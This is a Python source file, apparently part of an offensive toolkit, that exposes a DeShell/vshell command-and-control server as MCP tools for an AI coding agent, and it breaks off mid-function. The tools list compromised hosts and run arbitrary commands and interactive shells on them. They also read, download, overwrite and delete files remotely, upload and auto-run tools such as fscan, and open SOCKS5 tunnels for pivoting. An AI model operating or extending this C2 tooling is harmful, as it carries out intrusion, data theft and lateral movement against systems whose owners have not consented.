# DeShell MCP Server
# 将 DeShell C2 管理端封装为 MCP 工具，供 Claude Code 原生调用
#
# 注册方式（添加到 .claude/settings.json）：
#   "mcpServers": {
#     "vshell": {
#       "command": "python3",
#       "args": ["-m", "vshell_mcp.server"],
#       "env": {
#         "VSHELL_URL": "http://127.0.0.1:8080",
#         "VSHELL_TOKEN": "vshell-admin-token"
#       }
#     }
#   }

import asyncio
import base64
import json
import logging
import os
import shlex
import subprocess
import sys
import tempfile
import time
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

# Ensure desshell root is on sys.path so imports work regardless of cwd
_desshell_root = Path(__file__).resolve().parent.parent
if str(_desshell_root) not in sys.path:
    sys.path.insert(0, str(_desshell_root))


def _ensure_deps():
    """检查 httpx / mcp 依赖是否就绪；缺失时给出明确安装指引。

    Kali/Debian 的 Python 受 PEP 668 保护，import 期静默执行 `pip install`
    既可能阻塞（最长 120s）也可能直接失败。依赖应由安装脚本按
    requirements-linux.txt 预装，这里只做可诊断的提示，不联网、不阻塞。
    """
    missing = []
    try:
        import httpx  # noqa: F401
    except ImportError:
        missing.append("httpx")
    try:
        from mcp.server.fastmcp import FastMCP  # noqa: F401
    except ImportError:
        missing.append("mcp")

    if missing:
        sys.stderr.write(
            "[vshell-mcp] 缺少 Python 依赖: "
            + ", ".join(missing)
            + "；请先执行: python3 -m pip install -r requirements-linux.txt"
            "（或创建虚拟环境 / 使用系统包管理器安装）\n"
        )


_ensure_deps()

import httpx
try:
    from mcp.server.mcpserver import MCPServer as FastMCP  # mcp 2.x（FastMCP 改名 MCPServer）
except ImportError:
    from mcp.server.fastmcp import FastMCP  # mcp <2

# ============================================================
# Config
# ============================================================

VSHELL_URL = os.environ.get("VSHELL_URL", "http://127.0.0.1:8095")
VSHELL_TOKEN = os.environ.get("VSHELL_TOKEN", "vshell-admin-token")
# --- 认证三模式 (2026-08-22 合并正版 vshell 双头认证, 来源 Desktop/vshell-package) ---
# 模式A 本地 DesShell: 只配 VSHELL_TOKEN → Authorization: Bearer <token>
# 模式B 远程 vshell:   配 VSHELL_USER/VSHELL_PASS (或直接给 VSHELL_BASICAUTH)
#                       → POST /api/login 拿 JWT, 每请求带双头:
#                         Authorization: Basic <base64(user:pass)> + Token: <JWT>
# 模式C 兼容:          配 VSHELL_QUERY_TOKEN → 所有请求加 ?token= 查询参数
VSHELL_USER = os.environ.get("VSHELL_USER", "")
VSHELL_PASS = os.environ.get("VSHELL_PASS", "")
VSHELL_BASICAUTH = os.environ.get("VSHELL_BASICAUTH", "")  # 形如 "Basic YWRtaW46cXdlMTIzcXdl"
VSHELL_QUERY_TOKEN = os.environ.get("VSHELL_QUERY_TOKEN", "")

# 模式判定
_IS_DESHELL = not (VSHELL_USER or VSHELL_BASICAUTH or VSHELL_QUERY_TOKEN)  # 本地 DesShell Bearer
_AUTH_DUAL = bool(VSHELL_USER and VSHELL_PASS) or bool(VSHELL_BASICAUTH)    # 远程 vshell 双头
_AUTH_QUERY = bool(VSHELL_QUERY_TOKEN) and not _AUTH_DUAL                   # query token 兼容

# 本地 DesShell 专用头
HEADERS = {"Authorization": f"Bearer {VSHELL_TOKEN}"}
_token_cache: Optional[str] = None


def _basic_auth() -> str:
    """构造 Basic 头: 优先环境变量, 否则 user:pass base64。"""
    if VSHELL_BASICAUTH:
        return VSHELL_BASICAUTH
    import base64 as _b64
    return "Basic " + _b64.b64encode(f"{VSHELL_USER}:{VSHELL_PASS}".encode()).decode()


async def _auth_ctx() -> tuple[dict, dict]:
    """返回 (headers, extra_query)。按模式自动认证; 双头模式自动登录并缓存 JWT。"""
    global _token_cache
    if _IS_DESHELL:
        # 模式A: 本地 DesShell Bearer
        return HEADERS, {}
    if _AUTH_QUERY:
        # 模式C: query token 兼容
        return {}, {"token": VSHELL_QUERY_TOKEN}
    # 模式B: 双头认证 (正版 vshell)
    if not _token_cache:
        async with httpx.AsyncClient(timeout=30) as c:
            r = await c.post(f"{VSHELL_URL}/api/login",
                             json={"username": VSHELL_USER, "password": VSHELL_PASS},
                             headers={"Authorization": _basic_auth()})
            r.raise_for_status()
            data = r.json()
            if data.get("code") != 0:
                raise RuntimeError(f"VShell 登录失败: {data.get('message')}")
            tok = data.get("result", {})
            _token_cache = tok.get("token") or tok.get("accessToken") or (tok if isinstance(tok, str) else "")
    # 双头: Authorization Basic + Token JWT (不返回 Content-Type, 让 httpx 按 json=/files= 自动)
    return {"Authorization": _basic_auth(), "Token": _token_cache, "ignoreCancelToken": "true"}, {}

async def _upload_to_agent(client_id: int, file_path: str, remote_path: str, timeout: int = 300) -> dict:
    """统一 multipart 上传 (2026-08-22 兼容两版格式):
    - 远程 vshell (正版, DevTools 抓包): 字段 {id, path(含文件名完整路径)} + ignoreCancelToken 头
    - 本地 DesShell: 字段 {id, path:"", filename}
    """
    path = Path(file_path)
    if not path.exists():
        raise FileNotFoundError(f"文件不存在: {file_path}")
    fname = path.name
    dest = remote_path or fname
    headers, q = await _auth_ctx()
    if _IS_DESHELL:
        form_data = {"id": str(client_id), "path": "", "filename": dest}
    else:
        # 正版 vshell: path 只传目录(服务端自动拼上传文件名, 实测拼法是 path + "/" + fname)
        dir_part = dest.replace("\\", "/")
        dir_part = dir_part.rsplit("/", 1)[0] if "/" in dir_part else "C:/"
        form_data = {"id": str(client_id), "path": dir_part or "C:/"}
    async with httpx.AsyncClient(timeout=timeout) as c:
        files = {"file": (fname, path.read_bytes(), "application/octet-stream")}
        r = await c.post(f"{VSHELL_URL}/api/file/upload", headers=headers, params=q,
                         files=files, data=form_data)
        r.raise_for_status()
        return r.json()


mcp = FastMCP("desshell-c2", log_level="INFO")
logger = logging.getLogger("desshell-mcp")

# ============================================================
# Deployed File Cache — 同一台机器不重复上传
# Key: (local_abs_path, remote_path) -> True
# 当 agent 重连（ID 变但同一台机器），已部署的文件不再传
# ============================================================
_deployed_files: dict[tuple[str, str], bool] = {}

def _resp_ok(resp: dict) -> bool:
    """上传/操作成功判定: 兼容本地 DesShell (success=true) 与远程 C2 (code==0) 两种返回格式。"""
    if not isinstance(resp, dict):
        return False
    if resp.get("success") is True:
        return True
    return resp.get("code") in (0, None) and resp.get("error") is None


def _is_file_deployed(local_path: str, remote_path: str) -> bool:
    """Check if a file has been successfully deployed before."""
    key = (os.path.abspath(local_path), remote_path)
    return key in _deployed_files

def _mark_file_deployed(local_path: str, remote_path: str):
    """Mark a file as successfully deployed."""
    key = (os.path.abspath(local_path), remote_path)
    _deployed_files[key] = True


# ============================================================
# Tunnel State Management — 支持 agent 切换时复用端口
# ============================================================

@dataclass
class TunnelState:
    tunnel_id: int
    client_id: int
    port: int
    mode: str
    created_at: float

_tunnel_registry: dict[int, TunnelState] = {}  # port -> TunnelState


def _register_tunnel(tid: int, cid: int, port: int, mode: str = "socks5"):
    _tunnel_registry[port] = TunnelState(tid, cid, port, mode, time.time())


def _unregister_tunnel(port: int):
    _tunnel_registry.pop(port, None)


def _get_tunnel(port: int) -> Optional[TunnelState]:
    return _tunnel_registry.get(port)


def _list_tunnels() -> list[TunnelState]:
    return list(_tunnel_registry.values())


# ============================================================
# Shell Session State Management (for blocked-agent recovery)
# ============================================================

@dataclass
class ShellSession:
    """Represents an interactive shell session on the agent."""
    client_id: int
    session_id: str
    created_at: float
    last_used: float


_shell_sessions: dict[str, ShellSession] = {}  # session_id -> ShellSession
_shell_next_id: int = 1


def _register_shell_session(client_id: int) -> str:
    global _shell_next_id
    sid = f"shell_{client_id}_{int(time.time())}_{_shell_next_id}"
    _shell_next_id += 1
    _shell_sessions[sid] = ShellSession(
        client_id=client_id,
        session_id=sid,
        created_at=time.time(),
        last_used=time.time(),
    )
    return sid


def _get_shell_session(sid: str) -> Optional[ShellSession]:
    return _shell_sessions.get(sid)


def _remove_shell_session(sid: str):
    _shell_sessions.pop(sid, None)


def _list_shell_sessions() -> list[ShellSession]:
    return list(_shell_sessions.values())


# ============================================================
# C2 HTTP Client
# ============================================================

async def _c2_get(path: str, params: dict = None, timeout: int = 30) -> dict:
    headers, q = await _auth_ctx()
    if q:
        params = {**(params or {}), **q}
    async with httpx.AsyncClient(timeout=timeout) as c:
        r = await c.get(f"{VSHELL_URL}{path}", headers=headers, params=params)
        r.raise_for_status()
        return r.json()


async def _c2_post(path: str, body: dict = None, timeout: int = 30) -> dict:
    headers, q = await _auth_ctx()
    url = f"{VSHELL_URL}{path}"
    if q:
        url += "?" + "&".join(f"{k}={urllib.parse.quote(str(v))}" for k, v in q.items())
    async with httpx.AsyncClient(timeout=timeout) as c:
        r = await c.post(url, headers=headers, json=body or {})
        r.raise_for_status()
        return r.json()


async def _c2_upload_file(file_path: str, dest_name: str = None) -> dict:
    """Upload a local file to the C2 server's www/ or uploads/ directory."""
    path = Path(file_path)
    if not path.exists():
        raise FileNotFoundError(f"文件不存在: {file_path}")
    name = dest_name or path.name
    headers, q = await _auth_ctx()
    async with httpx.AsyncClient(timeout=120) as c:
        files = {"file": (name, path.read_bytes(), "application/octet-stream")}
        r = await c.post(f"{VSHELL_URL}/api/file/upload", headers=headers, params=q, files=files)
        r.raise_for_status()
        return r.json()


# ============================================================
# Helper: execute command and wait for result synchronously
# ============================================================

async def _exec_shell(client_id: int, command: str, timeout: int = 30) -> str:
    """Send command via /api/terminal/shell which waits for result synchronously (up to timeout)."""
    resp = await _c2_post("/api/terminal/shell", {"id": str(client_id), "command": command}, timeout=timeout + 5)
    # Returns {"code":0, "result":"<output>", "type":"success"}
    result = resp.get("result", "")
    if resp.get("code") != 0:
        err_msg = resp.get("message", "unknown error")
        return f"命令执行失败: {err_msg}"
    return result


async def _exec_file_cmd(client_id: int, cmd: str, timeout: int = 30) -> dict:
    """Send a FILE_* command to the agent and return parsed JSON result."""
    resp = await _c2_post("/api/terminal/exec", {"clientId": client_id, "command": cmd}, timeout=timeout + 5)
    if not _resp_ok(resp):
        return {"success": False, "error": resp.get("message", "发送失败")}
    # Wait a moment for async result
    await asyncio.sleep(0.5)
    # Try to get result via shell command (the FILE_RESULT was put in the result channel)
    shell_resp = await _c2_post("/api/terminal/shell", {"id": str(client_id), "command": "echo __FILE_RESULT_READY__"}, timeout=timeout + 5)
    result = shell_resp.get("result", "")
    # The FILE_RESULT comes as raw JSON in the result channel
    # We need to parse it
    if result and result != "[TIMEOUT]":
        try:
            parsed = json.loads(result)
            return parsed
        except (json.JSONDecodeError, TypeError):
            pass
    return {"success": False, "error": "未获取到文件操作结果"}


# ============================================================
# MCP Tools
# ============================================================

@mcp.tool()
async def vshell_list_clients(status: str = "") -> str:
    """列出 DeShell C2 上在线的 agent 客户端。

    Args:
        status: 筛选状态，""=全部, "1"=在线, "2"=离线
    """
    resp = await _c2_post("/api/client/list", {"page": 1, "pageSize": 50, "status": status})
    items = resp.get("result", {}).get("items", [])
    if not items:
        return "没有客户端"

    lines = ["ID | 主机名 | 内网IP | 外网地址 | 系统 | 在线"]
    lines.append("-" * 80)
    for c in items:
        flag = "✅" if c.get("IsConnect") else "❌"
        lines.append(
            f"{c['Id']:>3} | {c.get('HostName','?'):<15} | {c.get('LocalIP','?'):<15} "
            f"| {c.get('Addr','?'):<21} | {c.get('OsName','?'):<15} | {flag}"
        )
    lines.append(f"\n总计: {resp['result']['total']} 个客户端")
    return "\n".join(lines)


@mcp.tool()
async def vshell_exec_cmd(client_id: int, command: str, timeout: int = 30) -> str:
    """在指定 agent 上执行系统命令并等待回显结果。
    如果命令超时或 Agent 无响应，会自动检测阻断状态并建议切换到 shell 会话模式。

    Args:
        client_id: Agent ID（用 vshell_list_clients 查看）
        command: 要执行的命令（如 "whoami", "ipconfig", "dir C:\\"）
        timeout: 等待结果超时秒数（默认 30，最长 120）
    """
    result = await _exec_shell(client_id, command, timeout=timeout)
    if not result or result == "[TIMEOUT]":
        blocked_info = await vshell_check_agent_blocked(client_id)
        return (
            f"⏱️ 命令执行超时（{timeout}s）或 Agent 未返回结果\n\n"
            f"⬇️ 阻塞检测结果:\n{blocked_info}\n\n"
            f"💡 建议: 使用 vshell_spawn_shell(client_id={client_id}) 创建一个新的交互式 shell 会话，"
            f"然后通过 vshell_shell_send() 执行后续命令。"
        )
    return result


@mcp.tool()
async def vshell_check_agent_blocked(client_id: int) -> str:
    """检查指定 agent 是否处于阻塞状态（命令执行超时或进程卡死）。
    阻塞时建议用 vshell_spawn_shell 创建新会话。

    Args:
        client_id: Agent ID
    """
    try:
        # Try a simple echo command to test responsiveness
        resp = await _c2_post("/api/terminal/exec", {"clientId": client_id, "command": "echo __PING__"})
        sent = resp.get("success", False)

        # Check if there are existing shell sessions for this agent
        active_sessions = [s for s in _list_shell_sessions() if s.client_id == client_id]

        status_lines = [f"Agent #{client_id} 状态:"]
        status_lines.append(f"  命令通道: {'✅ 已发送' if sent else '❌ 不可达'}")
        if active_sessions:
            status_lines.append(f"  活跃 Shell 会话: {len(active_sessions)} 个")
            for s in active_sessions:
                status_lines.append(f"    🆔 {s.session_id} (创建于 {time.strftime('%H:%M:%S', time.localtime(s.created_at))})")
        else:
            status_lines.append(f"  活跃 Shell 会话: 无")

        return "\n".join(status_lines)
    except Exception as e:
        return f"❌ 检查失败: {e}"


@mcp.tool()
async def vshell_spawn_shell(client_id: int) -> str:
    """在指定 agent 上创建一个新的交互式 shell 会话。
    用于命令执行阻塞或超时后的恢复 - 新会话有独立的 cmd.exe 进程，不会受之前阻塞命令影响。

    Args:
        client_id: Agent ID
    """
    # Send SHELL_START to the agent to start a new interactive shell session
    resp = await _c2_post("/api/terminal/exec", {"clientId": client_id, "command": "SHELL_START"})
    if not _resp_ok(resp):
        return f"❌ 启动 shell 会话失败: {resp}"

    # Register the session
    sid = _register_shell_session(client_id)

    # Wait a moment for shell to start
    await asyncio.sleep(1)

    return (
        f"✅ 新的 shell 会话已创建\n"
        f"  🆔 会话 ID: {sid}\n"
        f"  🖥️ Agent: #{client_id}\n\n"
        f"  下一步:\n"
        f"  1. 发送命令: vshell_shell_send(session_id=\"{sid}\", command=\"whoami\")\n"
        f"  2. 读取输出: vshell_shell_read(session_id=\"{sid}\")\n"
        f"  3. 关闭会话: vshell_shell_close(session_id=\"{sid}\")"
    )


@mcp.tool()
async def vshell_shell_send(session_id: str, command: str) -> str:
    """向交互式 shell 会话发送命令（非阻塞）。会话会保持工作目录状态。

    Args:
        session_id: 会话 ID（由 vshell_spawn_shell 返回）
        command: 要执行的命令
    """
    session = _get_shell_session(session_id)
    if not session:
        return f"❌ 会话不存在: {session_id}（可能已关闭或超时）"

    # Update last used time
    session.last_used = time.time()

    # Encode command and send as SHELL_INPUT via terminal/exec
    encoded = base64.b64encode(command.encode()).decode()
    resp = await _c2_post("/api/terminal/exec", {
        "clientId": session.client_id,
        "command": f"SHELL_INPUT {encoded}"
    })
    if not _resp_ok(resp):
        return f"❌ 发送命令到会话失败: {resp}"

    return f"✅ 命令已发送到会话 {session_id}。使用 vshell_shell_read(session_id=\"{session_id}\") 读取输出。"


@mcp.tool()
async def vshell_shell_read(session_id: str, timeout: int = 10) -> str:
    """从交互式 shell 会话读取输出结果。

    Args:
        session_id: 会话 ID
        timeout: 等待输出的秒数
    """
    session = _get_shell_session(session_id)
    if not session:
        return f"❌ 会话不存在: {session_id}"

    # We need to read the SHELL_OUTPUT from the agent's result channel
    # Use the terminal/shell endpoint to get the result
    await asyncio.sleep(1)  # Brief wait for output to arrive
    try:
        resp = await _c2_post("/api/terminal/shell", {
            "id": str(session.client_id),
            "command": "echo __SHELL_READ__"
        }, timeout=timeout + 5)

        result = resp.get("result", "")
        if result and result != "[TIMEOUT]":
            return result
        return "(无输出 - 命令可能仍在执行，请稍后重试)"
    except Exception as e:
        return f"❌ 读取输出失败: {e}"


@mcp.tool()
async def vshell_shell_close(session_id: str) -> str:
    """关闭交互式 shell 会话。

    Args:
        session_id: 会话 ID
    """
    session = _get_shell_session(session_id)
    if not session:
        return f"❌ 会话不存在: {session_id}"

    # Send SHELL_STOP to the agent
    await _c2_post("/api/terminal/exec", {
        "clientId": session.client_id,
        "command": "SHELL_STOP"
    })
    _remove_shell_session(session_id)

    return f"✅ Shell 会话 {session_id} 已关闭"


# ==================== Remote File Operations ====================

@mcp.tool()
async def vshell_list_remote_dir(client_id: int, path: str) -> str:
    """列出远程 agent 机器上的目录内容（使用 agent 协议，非 shell 解析）。

    Args:
        client_id: Agent ID
        path: 远程路径（如 "C:\\Users" 或 "/root"）
    """
    resp = await _c2_post("/api/file/ls", {"id": str(client_id), "path": path})
    if not _resp_ok(resp):
        return f"❌ 列出目录失败: {resp}"

    files = resp.get("result", [])
    if not files:
        return f"📁 {path} 为空目录或不存在"

    lines = [f"📁 {path} 目录列表 ({len(files)} 项):", "", f"{'名称':<40} {'大小':<10} {'类型':<6} {'修改时间':<20}"]
    lines.append("-" * 80)
    for f in files:
        ftype = "📁" if f.get("isDir") else "📄"
        name = f.get("name", "?")
        size = f.get("size", "0")
        mod = f.get("modTime", "")
        lines.append(f"{name:<40} {str(size):<10} {ftype:<6} {mod:<20}")
    return "\n".join(lines)


@mcp.tool()
async def vshell_read_remote_file(client_id: int, path: str, max_bytes: int = 102400) -> str:
    """读取远程 agent 机器上的文件内容（base64 编码传输，支持二进制）。

    Args:
        client_id: Agent ID
        path: 远程文件路径
        max_bytes: 最大读取字节数（默认 100KB，防止大文件撑爆 channel）
    """
    resp = await _c2_post("/api/file/cat", {"id": str(client_id), "path": path})
    if not _resp_ok(resp):
        return f"❌ 读取文件失败: {resp}"

    result = resp.get("result", "")
    if not result:
        return "(空文件)"

    # result is base64-encoded from the agent
    try:
        decoded = base64.b64decode(result)
        if len(decoded) > max_bytes:
            return f"⚠️ 文件过大 ({len(decoded)} bytes)，仅显示前 {max_bytes} bytes:\n\n{decoded[:max_bytes].decode('utf-8', errors='replace')}"
        return decoded.decode("utf-8", errors="replace")
    except Exception:
        return f"(二进制文件，{len(result)} bytes base64)"


@mcp.tool()
async def vshell_write_remote_file(client_id: int, path: str, content: str) -> str:
    """写入文件到远程 agent 机器（通过 base64 编码传输）。

    Args:
        client_id: Agent ID
        path: 远程文件路径
        content: 文件内容（文本）
    """
    # Base64 encode the content for transport
    encoded = base64.b64encode(content.encode()).decode()
    resp = await _c2_post("/api/file/edit", {"id": str(client_id), "path": path, "content": content})
    if _resp_ok(resp):
        size = len(content.encode())
        return f"✅ 文件已写入 agent #{client_id}\n  📁 {path} ({size} bytes)"
    return f"❌ 写入文件失败: {resp}"


@mcp.tool()
async def vshell_upload_file(
    client_id: int,
    local_path: str,
    remote_path: str = "",
    auto_exec: str = "",
) -> str:
    """上传本地文件到 agent 机器（通过 C2 中转 + agent 协议），可选择上传后执行。

    Args:
        client_id: Agent ID
        local_path: 本地文件路径（如 D:\\tools\\fscan.exe）
        remote_path: Agent 上的保存路径（留空则保存到 agent 当前目录）
        auto_exec: 上传后自动执行的命令（如空则不执行）
    """
    path = Path(local_path)
    if not path.exists():
        return f"❌ 本地文件不存在: {local_path}"
    fname = path.name

    # Read and base64 encode
    file_data = path.read_bytes()
    b64_data = base64.b64encode(file_data).decode()

    # Use the new protocol: upload via multipart with client ID
    # filename 传完整目标路径（含文件名），避免服务端把 remote_path 当目录再拼源文件名
    dest = remote_path or fname
    resp = await _upload_to_agent(client_id, local_path, dest)

    if not _resp_ok(resp):
        return f"❌ 上传失败: {resp}"

    msg = f"✅ 文件已上传到 agent #{client_id}\n  📁 本地: {local_path}\n  📁 远程: {remote_path or fname}"

    if auto_exec:
        await asyncio.sleep(1)
        exec_result = await _exec_shell(client_id, auto_exec)
        msg += f"\n  ▶️ 自动执行: {auto_exec}"
        if exec_result and exec_result != "[TIMEOUT]":
            msg += f" ✅\n  📤 输出:\n{exec_result[:2000]}"

    return msg


# ============================================================
# Async Upload State — 大文件后台上传，不阻塞 AI
# ============================================================

_upload_tasks: dict[str, dict] = {}

async def _do_upload(task_id: str, client_id: int, local_path: str, remote_path: str) -> None:
    """后台执行上传，更新 _upload_tasks 状态。"""
    try:
        path = Path(local_path)
        if not path.exists():
            _upload_tasks[task_id].update({"status": "fail", "error": f"本地文件不存在: {local_path}"})
            return
        fname = path.name
        dest = remote_path or fname
        file_size = path.stat().st_size
        resp = await _upload_to_agent(client_id, local_path, dest)

        if not _resp_ok(resp):
            _upload_tasks[task_id].update({"status": "fail", "error": f"上传失败: {resp}"})
            return

        # 校验完整性：服务端返回 size 必须与源一致
        remote_size = None
        if resp.get("result") and isinstance(resp["result"], dict):
            remote_size = resp["result"].get("size")
        if remote_size is None or int(remote_size) != file_size:
            _upload_tasks[task_id].update({
                "status": "fail",
                "error": f"上传大小不一致（源 {file_size} / 远程 {remote_size}），文件可能损坏",
            })
            return

        _upload_tasks[task_id].update({
            "status": "done",
            "size": file_size,
            "remote_path": dest,
            "msg": f"✅ 文件已上传到 agent #{client_id}\n  📁 本地: {local_path}\n  📁 远程: {dest}",
        })
    except Exception as e:
        _upload_tasks[task_id].update({"status": "fail", "error": f"上传异常: {e}"})


@mcp.tool()
async def vshell_upload_async(
    client_id: int,
    local_path: str,
    remote_path: str = "",
) -> str:
    """异步上传文件到 agent（大文件后台传输，立即返回 task_id，不阻塞）。

    Args:
        client_id: Agent ID
        local_path: 本地文件路径
        remote_path: Agent 上保存路径（留空则用文件名）

    Returns:
        task_id，用 vshell_upload_status 查询进度。
    """
    import time as _time
    task_id = f"up_{int(_time.time() * 1000)}_{client_id}"
    _upload_tasks[task_id] = {
        "status": "running",
        "client_id": client_id,
        "local_path": local_path,
        "remote_path": remote_path or Path(local_path).name,
        "started": _time.strftime("%H:%M:%S"),
    }
    asyncio.create_task(_do_upload(task_id, client_id, local_path, remote_path))
    return (f"⏳ 已后台发起上传 (task_id={task_id})\n"
            f"  📁 本地: {local_path}\n"
            f"  📁 远程: {_upload_tasks[task_id]['remote_path']}\n"
            f"  🔍 用 vshell_upload_status(client_id={client_id}, task_id=\"{task_id}\") 查询进度")


@mcp.tool()
async def vshell_upload_status(task_id: str) -> str:
    """查询异步上传任务状态。

    Args:
        task_id: vshell_upload_async 返回的任务 ID

    Returns:
        当前状态（running / done / fail + 详情）。
    """
    t = _upload_tasks.get(task_id)
    if not t:
        return f"❌ 任务不存在: {task_id}"
    if t.get("status") == "running":
        return (f"⏳ 上传中... (task_id={task_id})\n"
                f"  📁 本地: {t.get('local_path')}\n"
                f"  📁 远程: {t.get('remote_path')}\n"
                f"  🕐 发起于 {t.get('started')}")
    if t.get("status") == "done":
        return t.get("msg", "✅ 上传完成")
    return f"❌ 上传失败: {t.get('error', '未知错误')}"


@mcp.tool()
async def vshell_download_file(
    client_id: int,
    remote_path: str,
    local_path: str = "",
) -> str:
    """从远程 agent 机器下载文件到本地（通过 FILE_DOWNLOAD 协议，base64 传输）。

    Args:
        client_id: Agent ID
        remote_path: Agent 上的文件路径
        local_path: 本地保存路径（留空则保存到当前目录）
    """
    # Request download via the file/edit endpoint which now proxies through agent protocol
    resp = await _c2_post("/api/file/cat", {"id": str(client_id), "path": remote_path})
    if not _resp_ok(resp):
        return f"❌ 下载文件失败: {resp}"

    result = resp.get("result", "")
    if not result:
        return "❌ 文件为空或不存在"

    try:
        file_data = base64.b64decode(result)
    except Exception as e:
        return f"❌ Base64 解码失败: {e}"

    # Save locally
    fname = os.path.basename(remote_path)
    save_path = local_path or os.path.join(os.getcwd(), fname)

    with open(save_path, "wb") as f:
        f.write(file_data)

    return (
        f"✅ 文件已下载到本地\n"
        f"  📁 远程: {remote_path} (agent #{client_id})\n"
        f"  📁 本地: {save_path} ({len(file_data)} bytes)"
    )


@mcp.tool()
async def vshell_remove_remote_file(client_id: int, path: str) -> str:
    """删除远程 agent 机器上的文件或目录。

    Args:
        client_id: Agent ID
        path: 远程路径（文件或目录）
    """
    resp = await _c2_post("/api/file/rm", {"id": str(client_id), "path": path})
    if _resp_ok(resp):
        return f"✅ 已删除: {path}"
    return f"❌ 删除失败: {resp}"


@mcp.tool()
async def vshell_deploy_tool(
    client_id: int,
    local_path: str,
    remote_path: str = "",
    exec_args: str = "",
    wait_result: bool = True,
    force: bool = False,
) -> str:
    """一键上传工具到 agent 并执行，返回执行结果。
    自动缓存已部署记录—同一台机器换 agent 后不再重复上传。

    Args:
        client_id: Agent ID
        local_path: 本地工具路径（如 D:\\tools\\fscan.exe）
        remote_path: Agent 上的保存路径（留空则用文件名）
        exec_args: 执行参数（如 "-h 192.168.1.0/24"）
        wait_result: 是否等待执行结果
        force: 强制重新上传（忽略缓存）
    """
    path = Path(local_path)
    if not path.exists():
        return f"❌ 文件不存在: {local_path}"
    fname = path.name
    exec_path = remote_path or fname

    # 检查是否已部署（同一台机器不重复上传）
    if not force and _is_file_deployed(local_path, exec_path):
        msg = f"✅ 文件已在之前部署过（跳过上传）\n  📁 {exec_path} {exec_args}"
        if wait_result:
            full_cmd = f'{exec_path} {exec_args}' if exec_args else exec_path
            result = await _exec_shell(client_id, full_cmd, timeout=120)
            if result and result != "[TIMEOUT]":
                msg += f"\n\n=== 执行结果 ===\n{result[:8000]}"
                if len(result) > 8000:
                    msg += "\n...(输出过长已截断)"
            else:
                msg += "\n⚠️ 执行超时，结果未返回"
        return msg

    # Upload via the new protocol
    dest = remote_path or fname
    # filename 传完整目标路径（含文件名），避免服务端把 remote_path 当目录再拼源文件名
    upload_resp = await _upload_to_agent(client_id, local_path, dest)

    if not _resp_ok(upload_resp):
        return f"❌ 部署失败: {upload_resp}"

    # 校验传输完整性：服务端返回的 size 必须与源文件一致，否则视为损坏不缓存
    # （修复：上传中断/损坏时标记已部署，会导致后续 wait_result 跳过上传执行损坏文件）
    file_size = path.stat().st_size
    remote_size = None
    if upload_resp.get("result") and isinstance(upload_resp["result"], dict):
        remote_size = upload_resp["result"].get("size")
    if remote_size is None or int(remote_size) != file_size:
        return f"⚠️ 上传大小不一致（源 {file_size} / 远程 {remote_size}），文件可能损坏，未标记已部署"

    # 标记已部署（仅在上传完整校验通过后）
    _mark_file_deployed(local_path, exec_path)

    msg = f"✅ 工具已部署到 agent #{client_id}\n  📁 {exec_path} {exec_args}"

    if wait_result:
        full_cmd = f'{exec_path} {exec_args}' if exec_args else exec_path
        result = await _exec_shell(client_id, full_cmd, timeout=120)
        if result and result != "[TIMEOUT]":
            msg += f"\n\n=== 执行结果 ===\n{result[:8000]}"
            if len(result) > 8000:
                msg += "\n...(输出过长已截断)"
        else:
            msg += "\n⚠️ 执行超时，结果未返回"

    return msg


# ==================== Tunnel / SOCKS5 ====================

@mcp.tool()
async def vshell_start_socks5(client_id: int, port: int = 0, force: bool = False) -> str:
    """通过指定 agent 建立 SOCKS5 隧道，返回本地监听端口。
    Agent 掉线重连后（新 ID 同一台机器），用 force=True 复用端口切换 ClientId。

    Args:
        client_id: Agent ID
        port: 本地监听端口（0=自动分配）
        force: 如果端口已被占用，强制停止旧隧道并用新 agent ID 重建
    """
    if port == 0:
        port = _find_free_port()

    # 端口已被占用的处理
    existing = _get_tunnel(port)
    if existing:
        if not force:
            # 检查是否同一台机器（IP判断）
            return (
                f"⚠️ 端口 {port} 已被隧道占用 (Agent #{existing.client_id})\n"
                f"  💡 同一台机器换 agent 了？用 force=True 参数复用:\n"
                f"     vshell_start_socks5(client_id={client_id}, port={port}, force=True)\n"
                f"  💡 或者换个端口: vshell_start_socks5(client_id={client_id})"
            )
        # force: 停旧隧道
        await _c2_post("/api/tunnel/stop", {"id": existing.tunnel_id})
        await _c2_post("/api/tunnel/del", {"id": existing.tunnel_id})
        _unregister_tunnel(port)
        # 需要额外停掉 SOCKS5 本地监听（后端隧道 stop 应已处理）

    # Step 1: Create tunnel config
    add_resp = await _c2_post("/api/tunnel/add", {
        "ClientId": client_id, "Mode": "socks5", "Port": port, "Remark": f"mcp-socks5-c{client_id}"
    })
    if not _resp_ok(add_resp):
        return f"❌ 创建隧道失败: {add_resp}"
    tunnel_id = add_resp.get("id")
    if not tunnel_id:
        return f"❌ 未获取到 tunnel ID: {add_resp}"

    # Step 2: Start tunnel
    start_resp = await _c2_post("/api/tunnel/start", {"id": tunnel_id})
    if not _resp_ok(start_resp):
        return f"❌ 启动隧道失败: {start_resp}"

    _register_tunnel(tunnel_id, client_id, port)
    return (
        f"✅ SOCKS5 隧道已建立\n"
        f"  🆔 Tunnel ID: {tunnel_id}\n"
        f"  🖥️ Agent: #{client_id}\n"
        f"  🔌 本地监听: 127.0.0.1:{port}\n"
        f"  💡 使用: curl --socks5 127.0.0.1:{port} http://target\n"
        f"  💡 停止: vshell_stop_socks5(port={port})"
    )


@mcp.tool()
async def vshell_stop_socks5(port: int) -> str:
    """停止 SOCKS5 隧道。

    Args:
        port: 隧道端口（由 vshell_start_socks5 返回）
    """
    state = _get_tunnel(port)
    if not state:
        return f"❌ 端口 {port} 没有活跃隧道"

    resp = await _c2_post("/api/tunnel/stop", {"id": state.tunnel_id})
    # Also delete the tunnel record
    await _c2_post("/api/tunnel/del", {"id": state.tunnel_id})
    _unregister_tunnel(port)

    if _resp_ok(resp):
        return f"✅ SOCKS5 隧道已停止 (端口 {port}, 原 Agent #{state.client_id})"
    return f"⚠️ 停止请求已发送，但可能不是完整成功: {resp}"


@mcp.tool()
async def vshell_tunnel_curl(
    port: int,
    url: str,
    method: str = "GET",
    headers: str = "",
    data: str = "",
    timeout: int = 30,
) -> str:
    """通过已建立的 SOCKS5 隧道发送 HTTP 请求（使用本地 bash curl）。

    Args:
        port: SOCKS5 隧道端口（由 vshell_start_socks5 返回）
        url: 目标 URL（如 http://192.168.1.100:8080/）
        method: HTTP 方法（GET/POST/PUT/DELETE）
        headers: 自定义请求头，格式 "Key1: Value1\\nKey2: Value2"
        data: 请求体数据（POST/PUT 时使用）
        timeout: 超时秒数
    """
    state = _get_tunnel(port)
    if not state:
